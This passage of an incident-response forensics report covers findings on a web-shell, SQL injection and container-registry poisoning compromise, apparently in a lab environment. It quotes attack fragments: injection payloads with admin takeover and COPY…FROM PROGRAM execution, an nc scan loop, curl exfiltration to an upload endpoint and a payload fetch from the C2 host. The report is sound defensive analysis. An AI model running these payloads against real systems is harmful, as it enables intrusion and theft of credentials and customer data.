- **Severity:** High (corroborating) · **Confidence:** **directly-observed** · **Affected assets:** web01
- **Evidence:** `supporting/web01_iis_access_analysis.txt`; raw logs in `supporting/web01_iis_logs/`.
- **Analysis:**
  - **Status:** 29,238 × `200`, 384 × `404`, 41 × `500`, 18 × `403` — i.e. the shells *worked*.
  - **Web-shell requests (200 = successful):** `put.ASHX` **1,247**, `f.ASHX` **502**, `g.ASHX` 145,
    `sh.ASHX` 140, `s.ASHX` 31, `e.ASHX` 13, `r.ASHX` 4, `y.ASHX` 2 (`srv.ASHX` 1×500 = a stale
    pipe handler). This matches the network session counts (NF-02/NF-09) and the exfil drop (DF-22).
  - **Clients:** the **App Gateway** path (`10.10.4.4`/`10.10.4.5`, i.e. the internet) issued the
    operator's `curl/7.88.1` and `Python-urllib/3.12` calls; the **workstations `10.10.2.10`–`10.10.2.16`
    (ws01–ws07)** issued the collector uploads to `put.ASHX` with a **blank User-Agent** (the
    PowerShell `Invoke-WebRequest` agent, cf. MF-14a); `10.10.1.30` (lnx01, `curl/8.5.0`) and
    `10.10.1.15` (fs01) also appear. This is independent, host-side proof of the **fleet-wide
    collection fan-in** to web01.
  - **`/Track.aspx`** (the SQLi endpoint, NF-01): 2,446 × `200` (57 × 404, 8 × 500) — legitimate
    tracking traffic mixed with the attacker's `ref=` probing.
  - **Anomaly — `/admin/Default.aspx`: 21,167 requests, ALL in the single hour 2026-12-06T19Z, all
    `sc-status 200`, from the gateway IPs (10.10.4.4/10.10.4.5).** ≈5.9 req/s for an hour against one
    admin page is consistent with automated hammering/enumeration rather than user browsing; recorded
    as an anomaly and flagged for corroboration (it may also be a gateway health probe or a lab load
    generator — see alternatives).
- **Corroboration:** NF-01/NF-02/NF-09 (wire) agree on URI set, methods and timing; DF-20/DF-22 agree
  on the on-disk artefacts; MF-14a agrees on the workstation collector.
- **Alternative explanations:** the `/robots.txt` (3,189) and `/admin/Default.aspx` volume from the
  gateway could be an **Azure Application Gateway health probe** or lab load-generation rather than the
  attacker; the coincidence of both inside the attack window means this is **inference**, not proof.
- **Assessment:** The host logs **independently confirm** the web-shell exploitation and the
  workstation→web01 collection. **MITRE:** T1190, T1505.003, T1059.003, T1041.
- **Recommendations:** Preserve/retain the W3SVC2 logs; ship IIS logs to the SIEM with the
  `cs-uri-stem` field; add detections on requests to `/uploads/**/*.ashx` and on the blank-UA
  workstation→web01 POST pattern.

## DF-26 — IIS logs carry the **true attacker source (X-Forwarded-For `37.27.52.19`)** + host-header fuzzing + tool staging

- **Summary:** The same W3C logs append `X-Forwarded-For` (original client) and record the `cs-host`
  header. The **real attack IP `37.27.52.19`** (the network-capture attacker, NF-01) appears on
  **25,088** requests; a long **host-header fuzz** and a **`put.ASHX` tool-staging** campaign are visible.
- **Severity:** High · **Confidence:** **directly-observed** · **Affected assets:** web01
- **Evidence:** `supporting/web01_iis_access_analysis.txt`; raw logs `supporting/web01_iis_logs/`.
- **Analysis:**
  - **Attribution:** every gateway-relayed request logs the original client `37.27.52.19` — the host
    log **independently names the attacker IP**, and cross-matches the wire capture (NF-01) exactly.
  - **Host-header fuzzing (cs-host):** `mizanpay.local`, `mizan-core.internal`, `mizan-core`,
    `portal.mizanchain.com`, `20.240.246.0` (the public IP), etc. → virtual-host/routing reconnaissance.
  - **KYC IDOR target `CUS-100007`:** `37.27.52.19` fuzzed many **uploadable extensions** under
    `/uploads/kyc/CUS-100007/` (`x.ashx`, `y.ASHX`, `web.config` case/`;`/`+` variants, `art.aspx.jpg`,
    `.phtml`, `.asa`, `.asax`, `.cs`, `.ascx`, `.master`, `.svc`, `.soap`, `.rem`, `.xamlx`,
    `mz.soap`) looking for an executable upload — the same customer enumerated from the k8s KYC pod
    (MF-05), linking the **web and cluster IDOR probes to one objective**.
  - **Tool staging on web01:** `put.ASHX?p=C:\Windows\Temp\{p,p2…p8,cl,cl3,srv2,srv3,chk}.ps1`,
    `sp.exe`, `gp.exe`, `ps.exe`, `vcruntime140(_1).dll` — the operator pushed **PowerShell paylods and
    helper binaries into web01's `C:\Windows\Temp`** via the upload shell.
  - Collector exit markers `…CUS-777777\[EXIT]0` (×14) close each workstation collection run (MF-14a).
- **Corroboration:** NF-01/NF-02 (attacker IP, shell URIs), MF-05 (CUS-100007 IDOR), DF-20/21 (shells/tools),
  MF-14a (collector).
- **Alternative explanations:** none material — the XFF value and the URI set are attacker-specific.
  The single-hour `/admin/Default.aspx` burst (DF-25) remains the only item best explained by the
  gateway/probe, and is flagged as such.
- **Assessment:** The host access log **pins the true origin IP and documents the full web attack
  surface** (shells, IDOR fuzzing, host-header probing, tool staging). **MITRE:** T1190, T1505.003,
  T1046, T1105, T1071.001.
- **Recommendations:** Ingress filtering for `X-Forwarded-For`; block execution from `uploads/`;
  alert on `*.ashx`/`*.ps1` written under the web root and on host-header mismatch.

## DF-27 — IIS logs archive the **entire SQLi exploit timeline** (admin takeover + PostgreSQL `COPY … PROGRAM` RCE)

- **Summary:** Because `/Track.aspx?ref=` was the SQLi vector, the IIS access log preserves **every
  attacker-injected SQL payload** (the `cs-uri-query` field). The decoded, redacted sequence is in
  `supporting/web01_sqli_payloads_redacted.txt` (120 payloads, 18:26:38Z → late).
- **Severity:** Critical · **Confidence:** **directly-observed** · **Affected assets:** web01, lnx01 (DB), fleet
- **Evidence:** `supporting/web01_sqli_payloads_redacted.txt` (values redacted); raw logs
  `supporting/web01_iis_logs/` (also redacted).
- **Analysis (chronology from the payloads; credential values removed):**
  1. **Boolean & UNION probing** (`' OR 1=1--`, `' UNION SELECT version(),…`) → confirms PostgreSQL.
  2. **Enumeration** via `pg_read_file`, `pg_roles`, `pg_database`, `information_schema.tables/columns`,
     `pg_extension`, `pg_available_extensions`, `current_setting(...)`.
  3. **Admin-account takeover:** `UPDATE admin_users SET role='admin' WHERE username='support'` and
     repeated `UPDATE admin_users SET password_hash='<REDACTED-HASH>'` (bcrypt variants tested with
     `crypt('<redacted>', password_hash)`), plus `ALTER TABLE … RENAME COLUMN` toggles to defeat
     caching — i.e. the attacker **reset the portal admin password and escalated the `support` user**.
  4. **RCE:** `COPY (…) TO PROGRAM …` and `CREATE TABLE … COPY … FROM PROGRAM 'id; hostname; uname -a; …'`
     — command output is written to a table (`artex_out`, `artx_<hex>`) and read back via `UNION SELECT`.
  5. **Tool/egress checks & recon:** `which curl wget nc nmap python3 …`, `getent hosts mizan-core …`,
     `nc -zv -w1 10.10.3.$i 6443` (scanning the k8s API), and `curl … -F customer=CUS-100007 -F
     "doc=@-;filename=lnx_v.txt" http://20.240.246.0/kyc/Upload.aspx` (staging output via the KYC upload).
  6. Later payloads (23:32–23:35Z) carry **base64-encoded scripts and a Kubernetes ServiceAccount token**
     used to `curl https://10.10.3.10:6443/apis/authorization.k8s.io/v1/selfsubjectrulesreviews` and to
     `POST …/namespaces/payments/pods` a pod referencing **`settlement-bank`** and the poisoned image
     `registry.corp.mizanchain.com:30500/mizan/settlement-engine:1.4.0` (image history comment
     `# hijack layer (pentest)`), confirming DF-16/MF-06 and prior F22.
     **The token value and all secrets are redacted; only their presence/location is recorded.**
- **Corroboration:** NF-01 (SQLi over the wire), MF-01 (PostgreSQL `COPY … FROM PROGRAM` in lnx01 memory),
  DF-02/DF-05/DF-16 (lnx01 disk scripts & registry poisoning), DF-22 (drop dir).
- **Alternative explanations:** none — the payloads are attacker-authored and introduced by `37.27.52.19`.
- **Assessment:** The host access log is effectively a **complete transcript of the exploit**, from
  injection to admin takeover to RCE to cluster token abuse. **MITRE:** T1190, T1505.003, T1059.004,
  T1078, T1552.001, T1552.005.
- **Recommendations:** Parameterise the `ref` query; least-privilege DB role (no `pg_read_file`/`COPY
  PROGRAM`); rotate the portal admin credential and the K8s SA token; audit `uploads/` for executable
  staging.

## DF-28 — k8s02: poisoned `settlement-engine` image emits `HIJACK-MARKER-v2` + full secret dump

- **Summary:** The k3s worker node k8s02 runs the tampered `settlement-engine` workload. Its pod
  logs (inside the image) contain an attacker banner **`HIJACK-MARKER-v2`** followed by stdout
  dumps of a **bank SFTP private key**, a **payment-signing EC private key**, the **entire process
  environment** (DB DSN, SMB credential, bank SFTP account) and a **Kubernetes ServiceAccount JWT**.
- **Severity:** Critical · **Confidence:** **directly-observed** (verbatim in the pod logs)
- **Affected assets:** k8s02; payments namespace (`settlement-engine`); downstream: PostgreSQL
  `mizanpay_v2`, `fs01` SMB share, bank SFTP, cluster API.
- **Source file / ref:** `osdisk-k8s02.vhd` →
  `/var/log/pods/payments_settlement-engine-*/settle/0.log`,
  `/var/log/containers/settlement-engine-*.log`.
- **Timestamps (UTC):** 2026-12-07T04:15:00Z, 05:15:00Z, 06:15:00Z (hourly CronJob).
- **Evidence (redacted):** `supporting/k8s02_settlement_hijack_redacted.txt`.
  Output line structure:
  `HIJACK-MARKER-v2` → `KEY bank_sftp_ed25519 <b64 priv>` → `KEY bank_sftp_ed25519.pub` →
  `KEY payment_signing.pem <b64 EC priv>` → `ENV <b64 repr(environ)>` → `TOKEN <b64 K8s SA JWT>` → `DONE`.
- **Analysis:** Only key **names/structure** are recorded here; **all values are redacted**.
  ENV non-secret values: `BANK_SFTP_HOST=sftp.bank099.example`, `BANK_SFTP_USER=mizanchain-settle`,
  `SMB_USER=svc_settle`, `SMB_DOMAIN=MIZAN`,
  `SMB_SHARE=\\fs01.corp.mizanchain.com\Treasury\Settlements`, `KUBERNETES_SERVICE_HOST=10.43.0.1:443`,
  `MIZANPAY_API_SERVICE_HOST=10.43.8.144:8443`. Redacted keys present: `GPG_KEY` (40),
  `DATABASE_URL` (102), `SMB_PASSWORD` (28). The pod suffix is the scheduled minute→epoch, confirming
  an hourly CronJob (29943735·60 = 1,796,616,900 = 2026-12-07T04:15:00Z).
- **Corroboration:** DF-16 / prior **F22** (registry poisoning of `settlement-engine:1.4.0`, layer
  history `# hijack layer (pentest)`); **MF-06** (poisoning strings in Linux process memory);
  DF-27 (k8s SA-token/IAM abuse from web01 SQLi).
- **Alternative explanations:** none — `HIJACK-MARKER-v2` is an attacker-planted literal and the
  dumped material (bank keys, DB DSN, SA token) is real environment content.
- **Assessment:** The poisoned image is a **standing collection/exfil implant** still serving in the
  cluster ≥12 h after the attack, repeatedly emitting stolen keys, DB/env credentials and a K8s SA
  token. **MITRE:** T1525, T1552.001, T1552.005, T1552.007, T1078.004, T1195.
- **Recommendations:** Remove/replace `settlement-engine:1.4.0`; rotate bank SFTP + payment-signing
  keys, the SMB/DB credentials and the affected SA token; scan the registry for other poisoned tags;
  add admission control / signed images.
- **References:** `supporting/k8s02_settlement_hijack_redacted.txt`.

## DF-29 — k8s02: application-pod access logs show post-exploitation KYC enumeration & traversal

- **Summary:** The `kyc-docs` pod log (inside the k8s02 image) records enumeration of KYC records
  (`CUS-100007`, `CUS-100014`) and **path-traversal probes** (`…/../../kyc.py`, `/kyc/../kubelet`,
  `/kyc/%2e%2e`) from client `127.0.0.1` and `10.42.1.1`.
- **Severity:** High · **Confidence:** **directly-observed** (log lines) / **inference** (attribution)
- **Affected assets:** k8s02; `kyc` namespace (`kyc-docs`); customer data.
- **Timestamps (UTC):** enumeration 2026-12-06T19:25:25Z, 19:52:01Z; traversal 2026-12-06T21:24–21:25Z.
- **Evidence:** `supporting/k8s02_pod_access_analysis.txt`; `api.log` (mizanpay-api) clean (negative).
- **Analysis:** Route histogram and the 5× repeated `../../kyc.py` and the `/kubelet` reference
  indicate deliberate source-file / kubelet discovery, consistent with the kubelet `/logs/` traversal
  toolkit seen on lnx01 (`s1.sh`/`s2.sh`, DF-11) and with the web01 SQLi cluster abuse (DF-27).
- **Corroboration:** DF-11 (kubelet traversal scripts), DF-27, prior F22.
- **Alternative explanations:** `127.0.0.1` could be an in-pod probe rather than the external
  attacker; may be an authorised app-health/scanning job. The `../../kyc.py` sequence and `/kubelet`
  probe are not consistent with ordinary health checks → **inference-level** attribution.
- **Assessment:** Post-exploitation discovery of KYC data and cluster internals on the worker node.
  **MITRE:** T1083, T1190, T1613.
- **Recommendations:** Input-normalise pod routes; restrict intra-pod network access and kubelet API.

## DF-30 — k8s02: no attacker shell on the node; `mzc-*`/`MZC-*` RunCommand activity is the lab's

- **Summary:** Review of k8s02 auditd (`.4`, 17:36–19:25Z), the 38 Azure RunCommand scripts and
  Falco events shows the `mzc-k8s-node`/`MZC-K8S-VERIFY-*`/`velociraptor-client` tooling and the
  `/etc/shadow` Falco hits are **lab/IR**, not attacker; no attacker command execution on the node.
- **Severity:** Informational · **Confidence:** **directly-observed** (negative result)
- **Affected assets:** k8s02.
- **Evidence:** `supporting/k8s02_runcommand_falco_notes.txt`, `supporting/k8s02_host_summary.txt`.
- **Analysis:** The 18:42–19:30Z audit window contains only monitoring (Azure Monitor/OTel,
  sysstat). RunCommand seq 37 (18:41:08Z) is a falco/guard status probe. Falco JSON contains no
  in-window alerts.
- **Alternative explanations:** attacker actions may have occurred in a container (not the host)
  and thus outside ascap; kubelet-level exploitation is captured on the wire (Network category).
- **Assessment:** **Anti-misattribution** — the attacker footprint on k8s02 is the poisoned workload
  (DF-28) and pod-level enumeration (DF-29), not host RunCommand tooling. **MITRE:** n/a.
- **Recommendations:** Continue to treat `MZC-*`/`mzc-*` and `agenticir.si` lab telemetry as
  environment-owned in correlation.

## DF-31 — k8s02 retains the capture directory that produced the shipped wire PCAPs

- **Summary:** `/tmp/zR0M2U/<uuid>/capture.cap` on k8s02 has the **exact byte sizes** and mtimes of
  the shipped `pcap-20261206T1848Z-k8s02.cap` (1,073,741,581 B) and `-k8s02b.cap` (3,969,212,410 B),
  proving those Network-category captures were produced on k8s02.
- **Severity:** Informational · **Confidence:** **corroborated** (size+time match; hashes not
  recomputed from the image due to read cost)
- **Affected assets:** k8s02.
- **Evidence:** `supporting/k8s02_host_summary.txt`; compare `network_forensics/evidence_inventory.md`
  (row 8/9 sizes) and `Forensics Image` manifest.
- **Analysis:** Establishes provenance/integrity linkage between the disk image and the wire captures.
- **Assessment:** Cross-source provenance confirmed (size + mtime; hash of the in-image copies not
  recomputed). **MITRE:** n/a.

## DF-32 — k8s01: registry access log documents the live supply-chain poisoning of `mizan/settlement-engine:1.4.0`

- **Summary:** The container registry on k8s01 (`infra/registry`, NodePort `30500`) was used to
  **overwrite the production tag `mizan/settlement-engine:1.4.0` four times** inside the attack
  window (23:02→23:37Z, 2026-12-06). The client was an in-cluster actor with UA `curl/8.5.0`
  (source `10.42.1.0`); each poisoned push was immediately re-pulled by the node's containerd
  (`10.42.0.1`, UA `containerd/v2.3.7-k3s1`) — the last at **23:37:55Z**.
- **Severity:** Critical · **Confidence:** **directly-observed** (registry HTTP access log, verbatim)
- **Affected assets:** k8s01 (registry), k8s02 (runs the image), payments namespace, downstream
  bank/DB/SMB secrets.
- **Source file / ref:** `osdisk-k8s01.vhd` →
  `/var/log/pods/infra_registry-5c955bd4c4-p47ts_9ea7606f-683c-4b88-9f0e-41afe7565736/registry/3.log`.
- **Timestamps (UTC):** recon 19:16–19:25Z; poisoning pushes **23:02:37, 23:35:41, 23:37:07,
  23:37:49Z**; node pull of final poison **23:37:55Z**.
- **Evidence:** `supporting/k8s01_registry_poisoning_notes.txt` (full method/URI table).
- **Analysis:** Push is pure **tag re-pointing** (no DELETE): `POST /v2/mizan/settlement-engine/blobs/uploads/`
  then `PUT …/blobs/uploads/<uuid>…` then `PUT …/manifests/1.4.0` → `201`. The first attempt
  (23:02:30) returned `400` ("OCI manifest found, but accept header does not support OCI manifests"),
  then succeeded at 23:02:37. Revisions `691d9673 → 882258ca → 70c5ae13 → fb50e716` were created in
  sequence. containerd pulled `691d9673`/`fb50e716` etc., i.e. the running workload was replaced live.
- **Corroboration:** DF-33 (layer contents), **DF-28** (workload output on k8s02), prior **F22**;
  Network category (k8s01/k8s02 wire captures).
- **Alternative explanations:** could the pushes be legitimate CI? **No** — the UA is `curl/8.5.0` from a
  pod (`10.42.1.0`), the content is the `HIJACK-MARKER` payload (DF-33), and it happened at 23:02–23:37Z
  in the attack window; legit CI would use `docker/containerd` push tooling.
- **Assessment:** Independent, host-side confirmation of the **supply-chain / registry-poisoning** step
  (prior F22) and the timeline that links it to the poison executing on k8s02 (DF-28).
  **MITRE:** T1195.002, T1525, T1610, T1608.
- **Recommendations:** Enforce image signing + admission control; make tag re-pointing auditable
  (immutable tags / digest pinning); rotate all secrets the workload could read; restrict who can push
  to `registry.corp.mizanchain.com`.
- **References:** `supporting/k8s01_registry_poisoning_notes.txt`.

## DF-33 — k8s01: layer dissection — clean `settle.py` replaced by `HIJACK-MARKER-v1` then `-v2`

- **Summary:** The poisoned image's injected layer overwrites `app/settle.py`. On disc we recovered
  **both** the clean original (2940 B) and the two hijack versions: a v1 (277 B) and the final v2
  (457 B), plus the image-config history entry that names the injection.
- **Severity:** Critical · **Confidence:** **directly-observed**
- **Affected assets:** k8s01 (registry blobs).
- **Source file / ref:** `osdisk-k8s01.vhd` → registry blobs
  `sha256:9d58a28b…`(clean), `sha256:46d26dd0…`(v1), `sha256:ba890ce3…`(v2); configs
  `sha256:fac5df3b…`(clean) & `sha256:f76e3c3e…`(poison).
- **Evidence:** `supporting/k8s01_registry_poisoning_notes.txt`.
- **Analysis:** Final config `f76e3c3e` history ends with
  `COPY app/settle.py # hijack v2 (marker+keys, 0644)` (entry 16; absent in the clean config).
  v2 `settle.py` prints `HIJACK-MARKER-v2`, base64 of every `/keys/*` file, base64 of `ENV`, base64 of
  the ServiceAccount token, then `DONE` — the **exact** output seen in the k8s02 pod logs (DF-28).
  Clean `settle.py` docstring (mirrored at `/opt/mizan-core/apps/settlement-engine/settle.py`) confirms
  the real app mounts `/keys/bank_sftp_ed25519` and `/keys/payment_signing.pem` (Secret `settlement-bank`).
- **Corroboration:** DF-28, DF-32; `/opt/mizan-core/manifests/10-apps.yaml` CronJob `schedule "15 * * * *"`.
- **Alternative explanations:** none — the config history entry is attacker-authored text and the payload
  is a purpose-built secret dumper.
- **Assessment:** The image's real business logic is replaced by a credential-harvesting implant.
  **MITRE:** T1195.002, T1552.001, T1552.007.
- **Recommendations:** Treat tag `1.4.0` and every blob above as compromised; rebuild from source and
  re-sign; hunt for the same marker/layer digest across the registry.

## DF-34 — k8s01: k3s control-plane + registry host; no attacker shell/dropped binary in the guest

- **Summary:** k8s01 is the k3s **server** node and registry host. Beyond the registry-API abuse
  (DF-32/33), no attacker-authored file, service or scheduled task was found in the guest rootfs.
- **Severity:** Informational · **Confidence:** **directly-observed** (negative result; sampled paths)
- **Affected assets:** k8s01.
- **Evidence:** `supporting/k8s01_host_summary.txt`.
- **Analysis:** `/opt/mizan-core` (build/deploy), `/root/handover` (`deployer.kubeconfig`,
  `k.haddad.kubeconfig` — identity names only), `/var/lib/rancher/k3s/server/manifests/*` all carry
  pre-attack mtimes (2026-12-05/06 18:09). Pod logs on this host are registry/postgres/api/coredns only.
- **Alternative explanations:** the attacker's in-cluster client (`10.42.1.0`) implies a pod run
  elsewhere; k8s01 was reached only via the registry API.
- **Assessment:** Anti-misattribution: k8s01's attacker role is **registry target/host**, not a shell
  target. **MITRE:** n/a.
- **Recommendations:** Restrict NodePort `30500` and the registry API to trusted clients/deploy CI.

## DF-35 — k8s01: capture spool matches the shipped k8s01 PCAP

- **Summary:** `/tmp/TLHFrE/74c0db21-fce1-4fe8-880f-047c9b5a6cd2/capture.cap` is **427,834,816 B**
  (spool mtime 2026-12-06 23:48) — identical size to the shipped
  `pcap-20261206T1848Z-k8s01.cap` (427,834,816 B; window 18:48:39→23:48:39Z).
- **Severity:** Informational · **Confidence:** **corroborated** (size+mtime match; in-image hash not
  recomputed due to read cost)
- **Affected assets:** k8s01.
- **Evidence:** `supporting/k8s01_host_summary.txt`; `network_forensics/evidence_inventory.md` row 7.
- **Assessment:** Provenance link between the k8s01 disk image and the Network-category capture.
  **MITRE:** n/a.

## DF-36 — egress01: lab egress NAT/proxy (HAProxy, deny mode); no attacker shell or persistence

- **Summary:** egress01 (10.10.0.4) is the **lab's egress gateway** — an HAProxy TLS/HTTP intercept
  proxy in **deny mode** (`/etc/haproxy/haproxy.cfg`, generated by `mizan-egress-apply`) plus an
  nftables `table ip mizan`, Elastic Agent, Azure Monitor and Velociraptor. No attacker-authored file,
  account, service, cron or SSH key was found; `auth.log` shows **only** root CRON sessions and lab
  RunCommand `sudo` (no interactive/SSH login at all).
- **Severity:** Informational · **Confidence:** **directly-observed** (config + logs) / negative result
- **Affected assets:** egress01.
- **Source file / ref:** `osdisk-egress01.vhd` (32,213,303,808 B; SHA-256 `9dfa4a3b…` = manifest),
  `/dev/sda1` ext4 `cloudimg-rootfs`.
- **Evidence:** `supporting/egress01_host_summary.txt`, `supporting/egress01_haproxy_egress_analysis.txt`.
- **Analysis:** The single non-root local account is `mzcadmin` (1000; in `sudo`), created 2026-12-04
  (lab build). `/etc/passwd` has no unexpected users; `/etc/systemd/system` holds only lab/MS/Velociraptor
  units; `/etc/crontab`+`/etc/cron.d` are stock. The only `sudo` in `auth.log` is the lab RunCommand
  `/var/lib/waagent/run-command/download/28` re-checking the `velociraptor-client.agenticir.si`
  allow-list entry. `waagent.log` shows only `ExtHandler` entries.
- **Alternative explanations:** the proxy could itself have been tampered with, but the config is the
  generated lab policy and its mtime (16:31Z) precedes the window.
- **Assessment:** egress01's forensic value is **as a sensor**, not a victim — it holds the egress
  **decision log** (DF-38). **MITRE:** n/a (anti-misattribution).
- **Recommendations:** Preserve the HAProxy egress log; treat the proxy as trusted-sensor evidence.

## DF-37 — egress01: egress policy explicitly allow-lists the attacker C2 IP `37.27.52.19`

- **Summary:** The lab egress allow-list `/etc/mizan-egress/allow-ip.txt` contains **`37.27.52.19`**
  (the ARTEX C2 / `artex.agenticir.si`), which the generator copies verbatim into
  `/etc/haproxy/allow-web-ip.lst` and into an nftables `ip daddr 37.27.52.19 accept` rule — i.e. the
  attacker host was an **explicitly permitted** egress destination.
- **Severity:** High (enabling condition) · **Confidence:** **directly-observed** (verbatim file)
- **Affected assets:** egress01 egress policy; all internal hosts.
- **Source file / ref:** `osdisk-egress01.vhd` → `/etc/mizan-egress/{allow-ip.txt,allow-domains.txt,mode}`,
  `/etc/haproxy/allow-web-ip.lst`. File mtime **2026-12-06 16:31Z** (pre-window).
- **Evidence:** `supporting/egress01_haproxy_egress_analysis.txt` (full allow-list in body).
- **Analysis:** `allow-ip.txt` = `20.118.99.224:1688`, `40.83.235.53:1688`, `37.27.52.19`. The
  colon-less `37.27.52.19` is treated as a whole-IP allow at both L4 (nftables) and the HTTP(S) proxy.
  Consequently DF-38 shows the C2 traffic **verdict=allow** while everything else external is **deny**.
- **Corroboration:** DF-38; NF-09/NF-13 (attacker host); the C2 connections in the wire captures.
- **Alternative explanations:** this may be a deliberate lab-scenario allowance (to let the simulated
  attack egress) rather than attacker tampering — **most likely**, because the whole config is lab-
  generated and predates the window. Either way it is a real exposure that enabled C2.
- **Assessment:** The C2 channel succeeded **because the egress proxy allowed it**; every other attacker
  outbound attempt was denied (DF-38). **MITRE:** T1090, T1571 (enabling).
- **Recommendations:** Remove the C2 IP from the allow-list; forbid whole-IP allows; require review of
  egress allow-list changes.

## DF-38 — egress01: HAProxy egress log documents attacker C2 & recon with allow/deny verdicts

- **Summary:** `/var/log/haproxy.log`(+`.1`) records 378,006 `MZC-PROXY` decisions (257,920 allow /
  117,982 deny / 1,969 would-deny). From the attack window they show the attacker's outbound attempts:
  repeated **C2 to `37.27.52.19`/`artex.agenticir.si`** (verdict=allow) from lnx01 (.30), web01 (.20)
  and k8s02 (.11), including `GET /lib.tgz` (payload fetch), `https://ifconfig.me` IP-check, and
  `example.com`/`neverssl.com`/`github.com` connectivity probes — the last three **verdict=deny (403)**.
  The SQLi `curl` POSTs to `http://20.240.246.0/kyc/Upload.aspx` are **deny (403)**.
- **Severity:** High · **Confidence:** **directly-observed** (proxy log, verbatim)
- **Affected assets:** lnx01, web01, k8s02; egress policy.
- **Source file / ref:** `osdisk-egress01.vhd` → `/var/log/haproxy.log` (22,380,544 B),
  `/var/log/haproxy.log.1` (61,998,821 B). Log tz `+00:00`.
- **Evidence:** `supporting/egress01_haproxy_egress_analysis.txt`.
- **Analysis:** Verbatim patterns (UA in `{}`): lnx01 `GET http://37.27.52.19/lib.tgz` `curl/8.5.0`
  20:29:19/23Z; web01 `sni="artex.agenticir.si"` `curl/8.21.0` 20:29:36Z; k8s02 `sni="artex.agenticir.si"`
  `Python-urllib/3.12` 19:57–20:02Z. Blocked recon: `host="ifconfig.me" url="/ip"` 19:57:53Z (lnx01) &
  19:57:54Z (k8s02, `Python-urllib/3.12`); `host="example.com"`/`neverssl.com` from web01 19:44–20:29Z;
  `host="20.240.246.0" POST /kyc/Upload.aspx` from lnx01 19:11:28/48/56Z (**403**). `20.240.246.0` is
  the Azure **App Gateway** egress identity (prior work), so those SQLi exfil POSTs failed at the proxy.
- **Corroboration:** wire `conn.log` (NF-10/NF-13); SQLi transcript (NF/disk web01); MF-11 (payload
  fetch to 37.27.52.19:8800 failed). The proxy adds the **verdict** (allowed vs blocked) that the raw
  flows lacked.
- **Alternative explanations:** allow-verdict lines to `es.agentic-ir.com`/`*.microsoft.com` are the lab
  telemetry/OS traffic (anti-misattribution), not attacker.
- **Assessment:** Independent host-side record of attacker egress, and of which attempts were blocked.
  **MITRE:** T1071.001, T1571, T1016, T1041 (attempts), T1090.
- **Recommendations:** Preserve the proxy log for correlation; block the C2 allow entry (DF-37); alert on
  non-allow egress denies from server VLAN hosts.

## DF-39 — egress01: capture spool is the provenance of the shipped egress01 PCAPs

- **Summary:** `/tmp/KrvQgc/` holds three `capture.cap` spools whose sizes **exactly match** the shipped
  egress01 wire captures: 1,073,741,174 (row 3), 4,294,967,283 (row 4), 4,294,947,309 B (row 5).
- **Severity:** Informational · **Confidence:** **corroborated** (size+mtime match)
- **Affected assets:** egress01.
- **Source file / ref:** `osdisk-egress01.vhd` → `/tmp/KrvQgc/92a15341…/capture.cap` (mtime 20:22),
  `…/c5651e39…/capture.cap` (21:13), `…/16615b7c…/capture.cap` (23:48).
- **Evidence:** `supporting/egress01_haproxy_egress_analysis.txt`; network `evidence_inventory.md` rows 3–5.
- **Analysis:** mtimes (20:22Z, 21:13Z, 23:48Z) align with the egress01 capture rollovers (network
  limitations §3). Small `.cap` fragments (65,880 / 8,048 / 4,591 B) are leftovers.
- **Assessment:** Confirms the network evidence was collected **on egress01** (same pattern as k8s01
  DF-35 / k8s02 DF-31). **MITRE:** n/a.

## DF-40 — egress01: no attacker persistence; agent/RunCommand artefacts are lab tooling

- **Summary:** All non-OS units and files (`elastic-agent.service`, `velociraptor_client.service`,
  `/opt/Elastic/Agent`, `/opt/microsoft/azuremonitoragent`, `azuremonitor*` units,
  `/tmp/{AZLoggingFacadeEvents_*,PipelineAgentDebugOutput,StateDir}`,
  `/var/lib/waagent/run-command/download/*`) are **lab telemetry/IR tooling** — not ARTEX.
- **Severity:** Informational (anti-misattribution) · **Confidence:** **directly-observed**
- **Affected assets:** egress01.
- **Evidence:** `supporting/egress01_host_summary.txt`.
- **Analysis:** The Velociraptor client (`velociraptor-client.agenticir.si`), Elastic Agent and Azure
  Monitor agent are pre-attack lab deployments (mtimes 2026-12-05/06/07); the RunCommand `sudo` line
  (DF-36) is the lab re-checking its own allow-list.
- **Assessment:** Excludes these from the IOC set (consistent with MF-13/NF-14). **MITRE:** n/a.

## Key questions answered (lnx01)

1. **Poisoned `settlement-engine:1.4.0` / deploy path?** Yes — DF-07 shows the attacker pulling
   the registry manifest for `settlement-engine:1.4.0` and checking digests; DF-03 shows them reading
   its `/keys`. Full image-build provenance is confirmed by the k8s01/k8s02 disks: **DF-32** (registry
   access log showing the tag re-point) and **DF-33** (poisoned layers).
2. **Persistence surviving the run?** Yes on lnx01: `/tmp/up.py` HTTP endpoint (DF-10). No SSH keys (DF-12).
3. **Web shell / dropped tooling hashable on disk?** Not on lnx01; the web shells live on **web01**
   (**DF-20** shells, **DF-21** toolkit hashes) — the lnx01 toolkit itself is hashed in
   `lnx01_tmp_file_inventory.txt`.
4. **MACB alignment?** `/tmp` mtimes (19:12Z→00:00Z) fall inside the 18:42Z–00:09Z incident window and
   match the wire/log timeline (`timeline.md`).
5. **Contradiction with prior work?** No. Disk **corroborates** prior F1/F5/F22 and memory MF-01/06/07/08/10/11.

## Technical decisions

| Decision | Rationale |
|---|---|
| Analyse VHDs in place with `guestfish --ro` (no raw conversion) | Windows disks are 127 GiB logical; avoids huge raw files and reads only used blocks |
| Extract only small `/tmp` files, skipping the root capture spool | 5.4 GB of `capture.cap` is lab traffic, not attacker data |
| Redact all secret values; store key-name inventory only | Mission constraint |
| Verify decompressed-VHD SHA-256 against the shipped manifest before analysis | Evidence integrity gate |

## Issues encountered

| Issue | Resolution |
|---|---|
| `virt-tar-out -x <path>` interpreted `-x` as **trace**, not exclude → 5 GB tar of the capture spool | Abandoned; used `guestfish find` + per-file `download` with error-tolerant (`-` prefixed) commands |
| Kernel `nbd` module unavailable (no `/dev/nbd*`) | Used libguestfs (`guestfish`/`virt-*`) instead of `qemu-nbd` |
| `guestfish … : cmd` argv form errored | Feed commands via stdin here-document |

---

# ca01 (10.10.1.25) — Enterprise Certification Authority (ADCS)

Image: `osdisk-ca01.vhd` (GPT: `sda1` EFI, `sda2` vfat, `sda3` NTFS `Windows`; `sda3` logical size
136,243,525,120 B). Decompressed size 136,367,309,312 B; recomputed SHA-256
`4830115af46dc22fe8cb1ee32eb3f257178ebc51585035b1017d2b9de8988a33` = manifest (`SHA256_MATCH`).
Analysis read-only with `guestfish -m /dev/sda3`. **Credential values are not reproduced**; redacted
copies live in `supporting/ca01_*`.

## DF-41 — ca01 CA host carried the attacker toolkit in `C:\Temp` (byte-identical to web01) + a Kerberos ticket

